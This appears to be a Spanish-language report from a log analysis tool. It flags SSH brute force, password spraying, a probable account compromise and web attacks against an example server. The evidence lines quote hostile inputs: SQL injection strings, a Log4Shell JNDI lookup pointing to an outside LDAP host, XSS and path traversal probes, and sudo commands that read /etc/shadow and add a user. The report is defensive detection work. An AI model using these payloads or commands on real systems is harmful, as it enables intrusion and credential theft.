# Reporte de análisis de logs

Generado: 2026-12-06 00:33:28 · Herramienta: loghunter

## Resumen

| Severidad | Hallazgos |
|---|---|
| 🔴 crítica | 3 |
| 🟠 alta | 5 |
| 🟡 media | 5 |
| 🔵 baja | 0 |

Archivos analizados: `examples/auth.log` (113 eventos de 113 líneas), `examples/access.log` (163 eventos de 163 líneas)

## Indicadores de compromiso (IPs)

| IP | Severidad | Reglas | Eventos | Primera vez | Última vez | Reputación |
|---|---|---|---|---|---|---|
| `203.0.113.45` | 🔴 crítica | SSH-001, SSH-003 | 49 | 2026-11-30 02:14:00 | 2026-11-30 02:17:19 | — |
| `198.51.100.77` | 🔴 crítica | WEB-001, WEB-002 | 8 | 2026-11-30 13:02:00 | 2026-11-30 13:07:03 | — |
| `203.0.113.99` | 🔴 crítica | WEB-001, WEB-002, WEB-003 | 33 | 2026-11-30 20:45:00 | 2026-11-30 20:48:00 | — |
| `198.51.100.23` | 🟠 alta | SSH-001, SSH-002 | 10 | 2026-11-30 04:40:00 | 2026-11-30 04:41:21 | — |
| `192.0.2.10` | 🟠 alta | SSH-004 | 1 | 2026-11-30 11:22:00 | 2026-11-30 11:22:00 | — |

## Hallazgos

### 1. 🔴 Acceso exitoso después de múltiples fallos — `203.0.113.45`

- **Regla:** SSH-003 · **Severidad:** crítica
- **MITRE ATT&CK:** [T1110](https://attack.mitre.org/techniques/T1110/), [T1078](https://attack.mitre.org/techniques/T1078/)
- **Periodo:** 2026-11-30 02:14:00 → 2026-11-30 02:17:19
- **Usuarios:** `deploy`

48 fallos desde 203.0.113.45 y luego acceso exitoso como 'deploy' (password). Posible cuenta comprometida. Después del acceso, 'deploy' ejecutó 4 comandos con sudo.

**Recomendación:** Tratar como incidente: confirmar con el dueño de 'deploy', cambiar su contraseña, cerrar sus sesiones, revisar los comandos ejecutados y bloquear la IP.

**Evidencia:**

```text
auth.log:44  Nov 30 02:16:52 condor-web sshd[5391]: Failed password for deploy from 203.0.113.45 port 34647 ssh2
auth.log:45  Nov 30 02:16:56 condor-web sshd[2230]: Failed password for deploy from 203.0.113.45 port 31409 ssh2
auth.log:46  Nov 30 02:17:00 condor-web sshd[1162]: Failed password for deploy from 203.0.113.45 port 49059 ssh2
auth.log:47  Nov 30 02:17:04 condor-web sshd[6884]: Failed password for deploy from 203.0.113.45 port 62326 ssh2
auth.log:48  Nov 30 02:17:08 condor-web sshd[8681]: Failed password for deploy from 203.0.113.45 port 40104 ssh2
auth.log:49  Nov 30 02:17:19 condor-web sshd[2653]: Accepted password for deploy from 203.0.113.45 port 62861 ssh2
auth.log:50  Nov 30 02:19:19 condor-web sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id
auth.log:51  Nov 30 02:22:19 condor-web sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
auth.log:52  Nov 30 02:25:19 condor-web sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/useradd -m -s /bin/bash soporte
auth.log:53  Nov 30 02:28:19 condor-web sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/crontab -e
```

### 2. 🔴 Ataque web: Inyección SQL — `198.51.100.77`

- **Regla:** WEB-001 · **Severidad:** crítica
- **MITRE ATT&CK:** [T1190](https://attack.mitre.org/techniques/T1190/)
- **Periodo:** 2026-11-30 13:02:00 → 2026-11-30 13:02:09

4 peticiones con patrones de Inyección SQL desde 198.51.100.77. 1 respuesta 200: revisar si el ataque tuvo éxito.

**Recomendación:** Revisar el endpoint afectado y usar consultas parametrizadas; revisar los logs de la base de datos para ver si hubo extracción de datos. Bloquear la IP.

**Evidencia:**

```text
access.log:46  198.51.100.77 - - [30/Nov/2026:13:02:03 -0500] "GET /productos?id=1%20UNION%20SELECT%20null,version()-- HTTP/1.1" 200 3794 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:45  198.51.100.77 - - [30/Nov/2026:13:02:00 -0500] "GET /productos?id=1%27%20OR%20%271%27%3D%271 HTTP/1.1" 500 5133 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:47  198.51.100.77 - - [30/Nov/2026:13:02:06 -0500] "GET /productos?id=1%20AND%20SLEEP(5) HTTP/1.1" 500 5158 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:48  198.51.100.77 - - [30/Nov/2026:13:02:09 -0500] "GET /productos?id=1%27%20UNION%20ALL%20SELECT%20table_name%20FROM%20information_schema.tables-- HTTP/1.1" 500 2381 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
```

### 3. 🔴 Ataque web: Log4Shell (CVE-2021-44228) — `203.0.113.99`

- **Regla:** WEB-001 · **Severidad:** crítica
- **MITRE ATT&CK:** [T1190](https://attack.mitre.org/techniques/T1190/)
- **Periodo:** 2026-11-30 20:48:00 → 2026-11-30 20:48:00

1 petición con patrones de Log4Shell (CVE-2021-44228) desde 203.0.113.99. 1 respuesta 200: revisar si el ataque tuvo éxito.

**Recomendación:** Verificar si alguna aplicación usa Log4j 2 vulnerable (< 2.17.1) y actualizarla; revisar conexiones salientes LDAP/RMI del servidor. Bloquear la IP.

**Evidencia:**

```text
access.log:145  203.0.113.99 - - [30/Nov/2026:20:48:00 -0500] "GET / HTTP/1.1" 200 2131 "-" "${jndi:ldap://203.0.113.99:1389/a}"
```

### 4. 🟠 Fuerza bruta contra SSH — `203.0.113.45`

- **Regla:** SSH-001 · **Severidad:** alta
- **MITRE ATT&CK:** [T1110.001](https://attack.mitre.org/techniques/T1110/001/)
- **Periodo:** 2026-11-30 02:14:00 → 2026-11-30 02:17:08
- **Usuarios:** `deploy`

48 intentos fallidos desde 203.0.113.45 (pico de 48 en 5 min).

**Recomendación:** Bloquear la IP (fail2ban o firewall), desactivar el login por contraseña y usar llaves SSH.

**Evidencia:**

```text
auth.log:1  Nov 30 02:14:00 condor-web sshd[4665]: Failed password for deploy from 203.0.113.45 port 35357 ssh2
auth.log:2  Nov 30 02:14:04 condor-web sshd[5370]: Failed password for deploy from 203.0.113.45 port 53913 ssh2
auth.log:3  Nov 30 02:14:08 condor-web sshd[5842]: Failed password for deploy from 203.0.113.45 port 37491 ssh2
auth.log:4  Nov 30 02:14:12 condor-web sshd[8500]: Failed password for deploy from 203.0.113.45 port 48165 ssh2
auth.log:5  Nov 30 02:14:16 condor-web sshd[2765]: Failed password for deploy from 203.0.113.45 port 32998 ssh2
auth.log:6  Nov 30 02:14:20 condor-web sshd[5845]: Failed password for deploy from 203.0.113.45 port 30811 ssh2
```

### 5. 🟠 Password spraying / enumeración de usuarios — `198.51.100.23`

- **Regla:** SSH-002 · **Severidad:** alta
- **MITRE ATT&CK:** [T1110.003](https://attack.mitre.org/techniques/T1110/003/), [T1087](https://attack.mitre.org/techniques/T1087/)
- **Periodo:** 2026-11-30 04:40:00 → 2026-11-30 04:41:21
- **Usuarios:** `admin`, `ftp`, `git`, `guest`, `oracle`, `pi`, `postgres`, `test`, `ubuntu`, `user`

198.51.100.23 probó 10 usuarios distintos en una ventana corta (9 intentos con usuarios que no existen).

**Recomendación:** Bloquear la IP, revisar si alguno de los usuarios existentes tiene contraseña débil y limitar quién puede entrar por SSH (AllowUsers).

**Evidencia:**

```text
auth.log:54  Nov 30 04:40:00 condor-web sshd[6375]: Failed password for invalid user admin from 198.51.100.23 port 35053 ssh2
auth.log:55  Nov 30 04:40:09 condor-web sshd[9343]: Failed password for invalid user test from 198.51.100.23 port 41353 ssh2
auth.log:56  Nov 30 04:40:18 condor-web sshd[3942]: Failed password for invalid user oracle from 198.51.100.23 port 39801 ssh2
auth.log:57  Nov 30 04:40:27 condor-web sshd[3318]: Failed password for invalid user postgres from 198.51.100.23 port 50957 ssh2
auth.log:58  Nov 30 04:40:36 condor-web sshd[6007]: Failed password for invalid user ubuntu from 198.51.100.23 port 37004 ssh2
auth.log:59  Nov 30 04:40:45 condor-web sshd[9427]: Failed password for invalid user user from 198.51.100.23 port 49234 ssh2
```

### 6. 🟠 Inicio de sesión directo como root — `192.0.2.10`

- **Regla:** SSH-004 · **Severidad:** alta
- **MITRE ATT&CK:** [T1078.003](https://attack.mitre.org/techniques/T1078/003/)
- **Periodo:** 2026-11-30 11:22:00 → 2026-11-30 11:22:00
- **Usuarios:** `root`

1 inicio de sesión como root por SSH desde 192.0.2.10.

**Recomendación:** Configurar 'PermitRootLogin no' y usar un usuario normal con sudo para tener trazabilidad.

**Evidencia:**

```text
auth.log:80  Nov 30 11:22:00 condor-web sshd[8088]: Accepted password for root from 192.0.2.10 port 40347 ssh2
```

### 7. 🟠 Ataque web: Cross-site scripting (XSS) — `198.51.100.77`

- **Regla:** WEB-001 · **Severidad:** alta
- **MITRE ATT&CK:** [T1189](https://attack.mitre.org/techniques/T1189/)
- **Periodo:** 2026-11-30 13:07:03 → 2026-11-30 13:07:03

1 petición con patrones de Cross-site scripting (XSS) desde 198.51.100.77. Ninguna respondió 2xx.

**Recomendación:** Escapar la salida HTML del parámetro afectado y configurar una Content-Security-Policy. Bloquear la IP.

**Evidencia:**

```text
access.log:53  198.51.100.77 - - [30/Nov/2026:13:07:03 -0500] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 404 3069 "-" "Mozilla/5.00 (Nikto/2.5.0)"
```

### 8. 🟠 Ataque web: Path traversal / lectura de archivos — `203.0.113.99`

- **Regla:** WEB-001 · **Severidad:** alta
- **MITRE ATT&CK:** [T1190](https://attack.mitre.org/techniques/T1190/), [T1083](https://attack.mitre.org/techniques/T1083/)
- **Periodo:** 2026-11-30 20:47:00 → 2026-11-30 20:47:00

1 petición con patrones de Path traversal / lectura de archivos desde 203.0.113.99. Ninguna respondió 2xx.

**Recomendación:** No construir rutas de archivo con datos del usuario; usar una lista de archivos permitidos. Bloquear la IP.

**Evidencia:**

```text
access.log:144  203.0.113.99 - - [30/Nov/2026:20:47:00 -0500] "GET /download?file=..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1" 403 6846 "-" "curl/8.5.0"
```

### 9. 🟡 Fuerza bruta contra SSH — `198.51.100.23`

- **Regla:** SSH-001 · **Severidad:** media
- **MITRE ATT&CK:** [T1110.001](https://attack.mitre.org/techniques/T1110/001/)
- **Periodo:** 2026-11-30 04:40:00 → 2026-11-30 04:41:21
- **Usuarios:** `admin`, `ftp`, `git`, `guest`, `oracle`, `pi`, `postgres`, `test`, `ubuntu`, `user`

10 intentos fallidos desde 198.51.100.23 (pico de 10 en 5 min).

**Recomendación:** Bloquear la IP (fail2ban o firewall), desactivar el login por contraseña y usar llaves SSH.

**Evidencia:**

```text
auth.log:54  Nov 30 04:40:00 condor-web sshd[6375]: Failed password for invalid user admin from 198.51.100.23 port 35053 ssh2
auth.log:55  Nov 30 04:40:09 condor-web sshd[9343]: Failed password for invalid user test from 198.51.100.23 port 41353 ssh2
auth.log:56  Nov 30 04:40:18 condor-web sshd[3942]: Failed password for invalid user oracle from 198.51.100.23 port 39801 ssh2
auth.log:57  Nov 30 04:40:27 condor-web sshd[3318]: Failed password for invalid user postgres from 198.51.100.23 port 50957 ssh2
auth.log:58  Nov 30 04:40:36 condor-web sshd[6007]: Failed password for invalid user ubuntu from 198.51.100.23 port 37004 ssh2
auth.log:59  Nov 30 04:40:45 condor-web sshd[9427]: Failed password for invalid user user from 198.51.100.23 port 49234 ssh2
```

### 10. 🟡 Herramienta de escaneo detectada — `198.51.100.77`

- **Regla:** WEB-002 · **Severidad:** media
- **MITRE ATT&CK:** [T1595](https://attack.mitre.org/techniques/T1595/)
- **Periodo:** 2026-11-30 13:02:00 → 2026-11-30 13:07:03

198.51.100.77 usó sqlmap, nikto (8 peticiones).

**Recomendación:** Bloquear la IP. Si el escaneo es un pentest autorizado, agregarla a la allowlist.

**Evidencia:**

```text
access.log:45  198.51.100.77 - - [30/Nov/2026:13:02:00 -0500] "GET /productos?id=1%27%20OR%20%271%27%3D%271 HTTP/1.1" 500 5133 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:46  198.51.100.77 - - [30/Nov/2026:13:02:03 -0500] "GET /productos?id=1%20UNION%20SELECT%20null,version()-- HTTP/1.1" 200 3794 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:47  198.51.100.77 - - [30/Nov/2026:13:02:06 -0500] "GET /productos?id=1%20AND%20SLEEP(5) HTTP/1.1" 500 5158 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:48  198.51.100.77 - - [30/Nov/2026:13:02:09 -0500] "GET /productos?id=1%27%20UNION%20ALL%20SELECT%20table_name%20FROM%20information_schema.tables-- HTTP/1.1" 500 2381 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
access.log:50  198.51.100.77 - - [30/Nov/2026:13:07:00 -0500] "GET /admin/ HTTP/1.1" 404 1083 "-" "Mozilla/5.00 (Nikto/2.5.0)"
access.log:51  198.51.100.77 - - [30/Nov/2026:13:07:01 -0500] "GET /.git/config HTTP/1.1" 404 8531 "-" "Mozilla/5.00 (Nikto/2.5.0)"
```

### 11. 🟡 Intentos fallidos de escalar privilegios con sudo

- **Regla:** SUDO-001 · **Severidad:** media
- **MITRE ATT&CK:** [T1548.003](https://attack.mitre.org/techniques/T1548/003/)
- **Periodo:** 2026-11-30 15:05:00 → 2026-11-30 15:07:00
- **Usuarios:** `practicante`

'practicante' falló 5 veces la contraseña de sudo.

**Recomendación:** Confirmar con el usuario; si no fue él, su cuenta puede estar comprometida.

**Evidencia:**

```text
auth.log:95  Nov 30 15:05:00 condor-web sudo: practicante : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/practicante ; USER=root ; COMMAND=/bin/bash
auth.log:96  Nov 30 15:07:00 condor-web sudo: practicante : 2 incorrect password attempts ; TTY=pts/0 ; PWD=/home/practicante ; USER=root ; COMMAND=/bin/bash
```

### 12. 🟡 Herramienta de escaneo detectada — `203.0.113.99`

- **Regla:** WEB-002 · **Severidad:** media
- **MITRE ATT&CK:** [T1595](https://attack.mitre.org/techniques/T1595/)
- **Periodo:** 2026-11-30 20:45:00 → 2026-11-30 20:45:28

203.0.113.99 usó gobuster (33 peticiones).

**Recomendación:** Bloquear la IP. Si el escaneo es un pentest autorizado, agregarla a la allowlist.

**Evidencia:**

```text
access.log:111  203.0.113.99 - - [30/Nov/2026:20:45:00 -0500] "GET /admin HTTP/1.1" 404 4141 "-" "gobuster/3.6"
access.log:112  203.0.113.99 - - [30/Nov/2026:20:45:00 -0500] "GET /backup HTTP/1.1" 404 3722 "-" "gobuster/3.6"
access.log:113  203.0.113.99 - - [30/Nov/2026:20:45:01 -0500] "GET /old HTTP/1.1" 404 7320 "-" "gobuster/3.6"
access.log:114  203.0.113.99 - - [30/Nov/2026:20:45:02 -0500] "GET /test HTTP/1.1" 404 4697 "-" "gobuster/3.6"
access.log:115  203.0.113.99 - - [30/Nov/2026:20:45:03 -0500] "GET /wp-admin HTTP/1.1" 404 527 "-" "gobuster/3.6"
access.log:116  203.0.113.99 - - [30/Nov/2026:20:45:04 -0500] "GET /api HTTP/1.1" 404 4302 "-" "gobuster/3.6"
```

### 13. 🟡 Enumeración de directorios (ráfaga de 404) — `203.0.113.99`

- **Regla:** WEB-003 · **Severidad:** media
- **MITRE ATT&CK:** [T1595.003](https://attack.mitre.org/techniques/T1595/003/)
- **Periodo:** 2026-11-30 20:45:00 → 2026-11-30 20:45:28

203.0.113.99 generó 33 respuestas 404 en 60 s (33 en total): típico de herramientas como gobuster o ffuf.

**Recomendación:** Bloquear o limitar la tasa de peticiones (rate limiting) de la IP.

**Evidencia:**

```text
access.log:111  203.0.113.99 - - [30/Nov/2026:20:45:00 -0500] "GET /admin HTTP/1.1" 404 4141 "-" "gobuster/3.6"
access.log:112  203.0.113.99 - - [30/Nov/2026:20:45:00 -0500] "GET /backup HTTP/1.1" 404 3722 "-" "gobuster/3.6"
access.log:113  203.0.113.99 - - [30/Nov/2026:20:45:01 -0500] "GET /old HTTP/1.1" 404 7320 "-" "gobuster/3.6"
access.log:114  203.0.113.99 - - [30/Nov/2026:20:45:02 -0500] "GET /test HTTP/1.1" 404 4697 "-" "gobuster/3.6"
access.log:115  203.0.113.99 - - [30/Nov/2026:20:45:03 -0500] "GET /wp-admin HTTP/1.1" 404 527 "-" "gobuster/3.6"
access.log:116  203.0.113.99 - - [30/Nov/2026:20:45:04 -0500] "GET /api HTTP/1.1" 404 4302 "-" "gobuster/3.6"
```

